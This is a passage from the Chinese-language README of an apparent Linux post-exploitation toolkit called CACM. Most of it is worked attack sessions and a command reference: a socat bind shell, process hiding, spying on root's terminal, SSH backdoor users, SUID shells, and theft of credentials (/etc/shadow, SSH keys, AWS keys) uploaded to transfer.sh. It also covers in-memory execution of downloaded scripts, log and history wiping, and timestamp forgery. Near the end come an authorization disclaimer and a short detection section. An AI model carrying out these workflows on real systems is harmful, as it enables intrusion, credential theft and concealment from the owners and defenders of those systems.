[🟡] SUID binary: /usr/bin/pkexec (potential CVE-2021-4034)
[🟢] Sudo permissions: alice ALL=(root) NOPASSWD: /usr/bin/systemctl

# 2. 下载渗透工具
CACM> bin nmap socat nc pspy
[*] Downloading static binaries...
[+] nmap: 12.3MB downloaded to /tmp/nmap
[+] socat: 2.1MB downloaded to /tmp/socat
[+] nc: 1.5MB downloaded to /tmp/nc
[+] pspy: 3.2MB downloaded to /tmp/pspy

# 3. 创建隐藏工作环境
CACM> xhome /dev/shm/.workspace
[+] Created hidden workspace: /dev/shm/.workspace
[+] Set permissions: 700
[+] Environment configured

# 4. 建立隐蔽后门
CACM> xtmux new -s persistence
[*] Created hidden tmux session: persistence
[+] Session will not appear in 'tmux list-sessions'

# 在隐藏会话中运行后门
CACM> xtmux send -s persistence "/tmp/socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash"

# 5. 隐藏关键进程
CACM> hide list
[*] Found processes to hide:
  PID: 15234 - socat TCP-LISTEN:4444
CACM> hide 15234
[+] Process 15234 hidden from ps, top, htop

# 6. 监控管理员活动
CACM> tit list
[*] Found admin sessions:
  PID: 9999 - /bin/bash (user: root)
  PID: 8888 - /bin/bash (user: admin)
CACM> tit read 9999
[*] Monitoring root session...
[2024-01-15 14:30:00] systemctl status ssh
[2024-01-15 14:30:15] tail -f /var/log/auth.log
[2024-01-15 14:30:30] mysql -u root -p
```

#### ssh_backdoor - SSH后门用户管理
**功能**: 创建和管理SSH后门用户，实现权限维持

**ATT&CK**: T1136.001 (创建账户：本地账户)

**用法**:
```bash
# 创建SSH后门用户
ssh_backdoor add backup_user

# 列出所有后门用户
ssh_backdoor list

# 删除后门用户
ssh_backdoor remove backup_user

# 隐藏用户（从who、w等命令中隐藏）
ssh_backdoor hide backup_user

# 测试SSH连接
ssh_backdoor test backup_user

# 配置SSH服务
ssh_backdoor config
```

#### suidshell - SUID Shell后门
**功能**: 创建SUID权限的shell后门，用于权限提升

**ATT&CK**: T1548.001 (滥用提升控制机制：Setuid和Setgid)

**用法**:
```bash
# 创建SUID shell后门
suidshell create /tmp/.shell

# 删除SUID shell后门
suidshell delete /tmp/.shell

# 列出现有的SUID shell
suidshell list
```

#### portmux - 端口复用
**功能**: 实现端口复用，在现有服务端口上建立隐蔽通道

**ATT&CK**: T1090.001 (内部代理)

**用法**:
```bash
# 设置端口复用（将22端口复用为4444）
portmux setup 22 4444 secret_trigger

# 激活端口复用
portmux activate target.com:22 secret_trigger

# 停用端口复用
portmux deactivate target.com:22 secret_trigger

# 测试端口复用
portmux test target.com 22 secret_trigger
```

#### historydel - 历史命令清理
**功能**: 删除shell历史命令记录，清除操作痕迹

**ATT&CK**: T1070.003 (指标移除：清除命令历史)

**用法**:
```bash
# 删除指定行范围的历史命令
historydel 100-200

# 删除包含特定关键词的历史命令
historydel keyword "password"

# 清空整个历史文件
historydel clear

# 删除最近N条命令
historydel last 50
```

#### sshmon - SSH监控和数据传输
**功能**: 监控SSH连接和数据传输，记录SSH会话内容

**ATT&CK**: T1040 (网络嗅探)

**用法**:
```bash
# 启动SSH监控
sshmon start

# 启动监控并指定输出文件
sshmon start --output /tmp/.ssh_logs

# 启动加密监控
sshmon start --encrypt secret_key

# 启动隐蔽模式监控
sshmon start --stealth --silent

# 查看监控状态
sshmon status

# 查看监控日志
sshmon logs

# 查看最近日志
sshmon logs --tail

# 查看原始日志
sshmon logs --raw

# 解密查看日志
sshmon logs --decrypt secret_key

# 停止监控
sshmon stop

# 清理所有监控数据
sshmon clean
```

### 案例3: 数据收集与隐蔽传输

```bash
# 1. 全面凭据收集
CACM> loot
[*] Collecting credentials and secrets...
[🔑] SSH Keys:
[+] /home/alice/.ssh/id_rsa (2048-bit RSA)
[+] /root/.ssh/id_rsa (4096-bit RSA)
[🔐] Password Files:
[+] /etc/shadow (readable via sudo)
[+] /var/backups/passwd.bak
[🎫] API Keys & Tokens:
[+] /home/alice/.aws/credentials
[+] /opt/webapp/.env (DB_PASSWORD=secret123)

# 2. 高级秘密扫描
CACM> np /etc/ /home/ /opt/ | less -R
[🔍] Advanced scanning with Chinese support...
[+] /etc/mysql/my.cnf: password = mysql_secret_2024
[+] /home/bob/.bashrc: export API_KEY=sk-1234567890abcdef
[+] /opt/app/config.ini: 数据库密码 = chinese_secret_123

# 3. 搜索特定文件
CACM> find_subdomains company.com /var/log /etc
[+] Found in /etc/nginx/sites-available/default:
    api.company.com
    admin.company.com
    internal.company.com

# 4. 搜索敏感信息
CACM> hgrep password /var/log/ /etc/ /home/
[📁] /var/log/mysql/error.log
   Line 245: Access denied for user 'backup'@'localhost' (using password: YES)
[📁] /etc/apache2/.htpasswd
   Line 1: admin:$apr1$xyz$encrypted_password_hash

# 5. 加密敏感数据
CACM> enc /home/alice/.ssh/id_rsa
[*] Encrypting with AES-256-GCM...
[+] Encrypted: /home/alice/.ssh/id_rsa.enc
CACM> enc /etc/shadow
[*] Encrypting system file...
[+] Encrypted: /tmp/.shadow.enc

# 6. 隐蔽传输数据
CACM> transfer /tmp/.shadow.enc --service transfer.sh --encrypt
[*] Double-encrypting for transfer...
[*] Uploading via transfer.sh...
[+] Upload successful!
[*] URL: https://transfer.sh/abc123/encrypted_data
[*] Auto-expires in: 14 days

# 7. 清理痕迹
CACM> shred -u /home/alice/.ssh/id_rsa
[+] Original key securely deleted
CACM> xlog /var/log/auth.log "192.168.1.100"
[*] Removed 23 lines containing attacker IP
CACM> xlog --systemd --service ssh
[*] Cleared SSH service logs (2.1MB removed)

# 8. 时间戳伪装
CACM> notime_cp /etc/passwd /tmp/.backup_passwd
[*] Copied with full timestamp preservation
CACM> ctime /tmp/.shadow.enc
[*] Set ctime to match mtime (appears older)
```

### 案例4: 网络代理与隐蔽通信

```bash
# 1. 建立TCP代理
CACM> xbounce :8080 internal.company.com:3306
[*] TCP proxy: 0.0.0.0:8080 -> internal.company.com:3306
[+] Proxy established for database access

# 2. 使用幽灵IP进行扫描
CACM> xghostip 10.255.255.255 192.168.1.0/24 -scan
[*] Using non-existing source IP: 10.255.255.255
[*] Stealth scanning target network...
[+] Responses captured via raw sockets

# 3. 隐蔽SSH连接
CACM> xssh admin@192.168.1.20 --stealth
[*] Establishing stealth SSH connection...
[*] Disabling host key checking...
[*] Suppressing connection logs...
[+] Connected without leaving traces

# 4. 隐蔽文件传输
CACM> xscp --stealth /tmp/tools.tar.gz admin@192.168.1.20:/tmp/.cache/
[*] Stealth SCP transfer initiated...
[*] Transfer completed: 15.2MB in 3.2s
[*] No logs generated on target system

# 5. 内存执行工具
CACM> dl https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | memexec
[*] Downloading linpeas.sh...
[*] Executing directly in memory...
[*] No disk artifacts created
[+] Memory execution completed
```

### 案例5: 高级反取证技术

```bash
# 1. 时间戳操作
CACM> notime /etc/passwd "touch /tmp/backdoor.sh"
[*] Executing at /etc/passwd timestamp...
[*] System time: 2024-01-10 08:30:15
[+] Backdoor created with legitimate timestamp

# 2. 全面日志清理
CACM> xlog /var/log/auth.log "Failed password.*192\.168\.1\.100"
[*] Removing failed login attempts...
[+] Cleaned 15 authentication failures

CACM> xlog /var/log/apache2/access.log "192\.168\.1\.100"
[*] Removing web access logs...
[+] Cleaned 234 access log entries

CACM> xlog --systemd --since "2024-01-15 10:00:00"
[*] Clearing recent systemd logs...
[+] Removed 5.2MB of recent system logs

# 3. 安全文件删除
CACM> shred -n 7 -u /tmp/sensitive_data.txt
[*] 7-pass secure deletion...
[+] File completely unrecoverable

# 4. 进程隐藏验证
CACM> hide status
[*] Hidden processes:
  PID: 15234 - socat (hidden from: ps, top, htop, pgrep)
  PID: 16789 - nc (hidden from: ps, top, htop, pgrep)
[+] 2 processes successfully hidden
```

## 📋 完整命令速查表

### 信息收集类
| 命令 | 功能 | ATT&CK | 示例 |
|------|------|--------|------|
| `sub` | 子域名发现 | T1590.005 | `sub example.com` |
| `ws` | 系统信息收集 | T1082 | `ws -v -o info.txt` |
| `scan` | 端口扫描 | T1046 | `scan 192.168.1.0/24 -p 22,80,443` |
| `dns` | DNS查询 | T1590.005 | `dns example.com MX` |
| `rdns` | 反向DNS查询 | T1590.005 | `rdns 192.168.1.0/24` |
| `xpty` | 终端用户发现 | T1033 | `xpty -v` |
| `edr` | 安全产品检测 | T1518.001 | `edr --type av` |

### 文件操作类
| 命令 | 功能 | ATT&CK | 示例 |
|------|------|--------|------|
| `wfind` | 可写目录查找 | T1083 | `wfind /tmp /var` |
| `hgrep` | 高级文本搜索 | T1083 | `hgrep password /etc/` |
| `find_subdomains` | 文件中搜索子域名 | T1083 | `find_subdomains company.com` |
| `enc` | 文件加密 | T1027 | `enc secret.txt` |
| `dec` | 文件解密 | T1027 | `dec secret.txt.enc` |
| `shred` | 安全删除 | T1070.004 | `shred -u sensitive.txt` |
| `np` | 高级秘密扫描 | T1552.001 | `np /etc/ \| less -R` |
| `loot` | 凭据收集 | T1552.001 | `loot --passwords` |

### 网络工具类
| 命令 | 功能 | ATT&CK | 示例 |
|------|------|--------|------|
| `dl` | 多协议下载 | T1071.001 | `dl https://example.com/file.txt` |
| `xbounce` | TCP流量转发 | T1090.001 | `xbounce :8080 target.com:80` |
| `xghostip` | 幽灵IP操作 | T1090.003 | `xghostip 10.0.0.1 target.com` |
| `xssh` | 隐蔽SSH连接 | T1021.004 | `xssh user@host --stealth` |
| `xscp` | 隐蔽文件传输 | T1021.004 | `xscp --stealth file.txt user@host:/tmp/` |
| `transfer` | 文件上传服务 | T1041 | `transfer file.txt --service transfer.sh` |

### 进程管理类
| 命令 | 功能 | ATT&CK | 示例 |
|------|------|--------|------|
| `hide` | 进程隐藏 | T1055 | `hide 1234` |
| `tit` | 用户输入监控 | T1056.001 | `tit read 1234` |
| `memexec` | 内存执行 | T1055 | `memexec /usr/bin/id` |
| `xsu` | 用户切换 | T1134.001 | `xsu root "id"` |

### 系统维持类
| 命令 | 功能 | ATT&CK | 示例 |
|------|------|--------|------|
| `xhome` | 隐藏工作目录 | T1564.001 | `xhome /tmp/.workspace` |
| `xtmux` | 隐藏tmux会话 | T1564.001 | `xtmux new -s hidden` |
| `bin` | 工具下载 | T1105 | `bin nmap curl jq` |
| `lpe` | 权限提升检测 | T1068 | `lpe --fast` |
| `ssh_backdoor` | SSH后门用户 | T1136.001 | `ssh_backdoor create backup_user` |
| `suidshell` | SUID shell后门 | T1548.001 | `suidshell create /tmp/.shell` |
| `portmux` | 端口复用 | T1090.001 | `portmux setup 22 4444` |
| `sshmon` | SSH监控 | T1040 | `sshmon start` |

### 时间戳操作类
| 命令 | 功能 | ATT&CK | 示例 |
|------|------|--------|------|
| `notime` | 时间戳伪装执行 | T1070.006 | `notime /etc/passwd "touch file"` |
| `ctime` | 修改创建时间 | T1070.006 | `ctime /tmp/file` |
| `notime_cp` | 时间戳保持复制 | T1070.006 | `notime_cp source.txt dest.txt` |

### 日志清理类
| 命令 | 功能 | ATT&CK | 示例 |
|------|------|--------|------|
| `xlog` | 日志清理 | T1070.003 | `xlog /var/log/auth.log "pattern"` |
| `historydel` | 历史命令清理 | T1070.003 | `historydel 100-200` |

### 实用工具类
| 命令 | 功能 | ATT&CK | 示例 |
|------|------|--------|------|
| `common` | 常用命令集合 | T1083 | `common lt /var/log` |

## 🔧 环境变量配置

### HS_TOKEN - 加密密钥
```bash
# 设置加密密钥
export HS_TOKEN="your_secret_key_here"

# 使用环境变量加密
echo "sensitive data" | enc

# 使用环境变量解密
cat encrypted_file.enc | dec
```

### CACM_HOME - 工作目录
```bash
# 设置CACM工作目录
export CACM_HOME="/tmp/.cacm_workspace"

# 工具会自动使用该目录存储临时文件
```

## ⚠️ 注意事项

### 1. 合法使用
- **仅限授权测试**: 本工具仅用于授权的渗透测试和安全研究
- **遵守法律法规**: 请严格遵守当地法律法规，不得用于非法活动
- **获得明确授权**: 使用前必须获得目标系统所有者的明确书面授权
- **记录测试活动**: 建议详细记录所有测试活动，便于后续分析和报告

### 2. 权限要求
- **Root权限功能**: 以下功能需要root权限
  - `notime` - 时间戳伪装执行
  - `ctime` - 修改文件创建时间
  - `notime_cp` - 完整时间戳复制
  - `hide` - 进程隐藏（部分功能）
  - `xlog --systemd` - systemd日志清理
- **普通用户功能**: 大部分功能可在普通用户权限下运行
- **权限提升**: 可使用 `lpe` 命令检测权限提升机会

### 3. 环境兼容性
- **主要支持**: Linux系统（Ubuntu, CentOS, Debian, RHEL等）
- **部分支持**: macOS（某些功能可能受限）
- **不支持**: Windows系统（建议使用WSL）
- **架构支持**: x86_64, ARM64

### 4. 检测规避
- **隐蔽模式**: 多数命令提供隐蔽选项（如 `--stealth`）
- **进程隐藏**: `hide` 命令可隐藏关键进程
- **日志清理**: `xlog` 命令可清理操作痕迹
- **时间戳伪装**: 时间戳操作命令可伪装文件创建时间
- **⚠️ 注意**: 无法保证100%隐蔽，高级EDR可能仍会检测

### 5. 数据安全
- **加密强度**: 使用AES-256-GCM加密算法
- **密钥管理**: 妥善保管 `HS_TOKEN` 环境变量
- **密钥丢失**: 丢失密钥将无法恢复加密数据
- **安全删除**: 使用 `shred` 命令安全删除敏感文件

### 6. 网络安全
- **代理使用**: 建议通过代理或VPN使用网络功能
- **流量加密**: 网络传输尽量使用加密协议
- **IP伪装**: 可使用 `xghostip` 进行IP地址伪装
- **连接隐蔽**: SSH/SCP命令提供隐蔽连接选项

### 7. 性能影响
- **资源消耗**: 某些功能（如大规模扫描）可能消耗大量系统资源
- **网络带宽**: 文件传输和下载功能会占用网络带宽
- **磁盘空间**: 工具下载和日志记录需要足够磁盘空间
- **建议**: 在测试环境中先验证性能影响

### 8. 故障排除
- **权限错误**: 检查是否有足够权限执行特定功能
- **网络问题**: 确认网络连接和防火墙设置
- **依赖缺失**: 某些功能可能需要系统依赖包
- **版本兼容**: 确保系统版本与工具兼容

## � 应急响应指南

### 检测到CACM工具的迹象
如果您是系统管理员或安全分析师，以下是检测CACM工具使用的指标：

#### 1. 文件系统指标
```bash
# 查找可疑的隐藏目录
find /tmp /dev/shm -name ".*" -type d 2>/dev/null

# 查找可疑的二进制文件
find /tmp /dev/shm -name "*cacm*" -o -name "*CACM*" 2>/dev/null

# 检查最近修改的可执行文件
find /tmp /dev/shm -type f -executable -mtime -1 2>/dev/null
```

#### 2. 进程监控
```bash
# 检查可疑进程
ps aux | grep -E "(socat|nc|ncat)" | grep -v grep

# 检查隐藏的tmux会话
ls -la /tmp/tmux-* 2>/dev/null

# 监控系统调用
strace -p <suspicious_pid> 2>&1 | grep -E "(ptrace|process_vm_readv)"
```

#### 3. 网络监控
```bash
# 检查可疑网络连接
netstat -tulpn | grep -E ":(4444|8080|1080)"

# 监控DNS查询
tcpdump -i any port 53 | grep -E "(crt\.sh|ip\.thc\.org)"

# 检查代理连接
lsof -i | grep -E "(LISTEN|ESTABLISHED)" | grep -v ":22\|:80\|:443"
```

#### 4. 日志分析
```bash
# 检查认证日志中的异常
grep -E "(Failed password|Invalid user)" /var/log/auth.log | tail -20

# 检查系统日志中的时间异常
journalctl --since "1 hour ago" | grep -E "(time|clock)"

# 检查文件访问日志
ausearch -f /etc/passwd -f /etc/shadow 2>/dev/null
```

### 清理和恢复
```bash
# 终止可疑进程
pkill -f "socat\|nc\|ncat"

# 清理临时文件
rm -rf /tmp/.*cacm* /dev/shm/.*workspace* 2>/dev/null

# 恢复系统时间（如果被修改）
ntpdate -s time.nist.gov

# 重置文件权限
chmod 644 /etc/passwd /etc/group
chmod 600 /etc/shadow
```

## �📚 参考资源

### 官方资源
- [项目GitHub地址](https://github.com/RuoJi6/CACM)
- [CACM工具文档](https://github.com/RuoJi6/CACM/wiki)
- [版本发布页面](https://github.com/RuoJi6/CACM/releases)

### 安全框架
- [MITRE ATT&CK Framework](https://attack.mitre.org/)
- [NIST Cybersecurity Framework](https://www.nist.gov/cyberframework)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)

### 技术文档
- [Go语言官方文档](https://golang.org/doc/)
- [Linux系统调用手册](https://man7.org/linux/man-pages/)
- [渗透测试执行标准(PTES)](http://www.pentest-standard.org/)

### 相关工具
- [fscan - 内网综合扫描工具](https://github.com/shadow1ng/fscan)
- [linPEAS - Linux权限提升检测](https://github.com/carlospolop/PEASS-ng)
- [hackshell - 渗透测试工具集](https://github.com/hackerschoice/hackshell)

### 学习资源
- [渗透测试学习路径](https://github.com/enaqx/awesome-pentest)
- [红队技术资源](https://github.com/yeyintminthuhtut/Awesome-Red-Teaming)
- [Linux安全加固指南](https://github.com/trimstray/linux-hardening-checklist)

## 🤝 贡献指南

### 报告问题
1. 在GitHub上创建Issue
2. 详细描述问题和复现步骤
3. 提供系统环境信息
4. 附上相关日志或截图

### 功能建议
1. 检查是否已有类似建议
2. 详细描述功能需求
3. 说明使用场景和价值
4. 考虑安全和合规性影响

### 代码贡献
1. Fork项目仓库
2. 创建功能分支
3. 编写代码和测试
4. 提交Pull Request
5. 等待代码审查

## 📄 许可证

本项目采用MIT许可证，详见[LICENSE](https://github.com/RuoJi6/CACM/blob/main/LICENSE)文件。

## 🔒 免责声明

**重要提醒**:

1. **合法使用**: 本工具仅供安全研究和授权渗透测试使用
2. **使用者责任**: 使用者需对自己的行为承担全部法律责任
3. **开发者免责**: 开发者不承担任何因误用或滥用本工具而产生的法律责任
4. **授权要求**: 使用前必须获得目标系统所有者的明确书面授权
5. **教育目的**: 本工具主要用于安全教育和防御能力提升

**使用本工具即表示您已阅读、理解并同意遵守上述条款。**

---

*最后更新: 2025年7月28日*
*版本: v1.0*
*作者: RuoJi6*
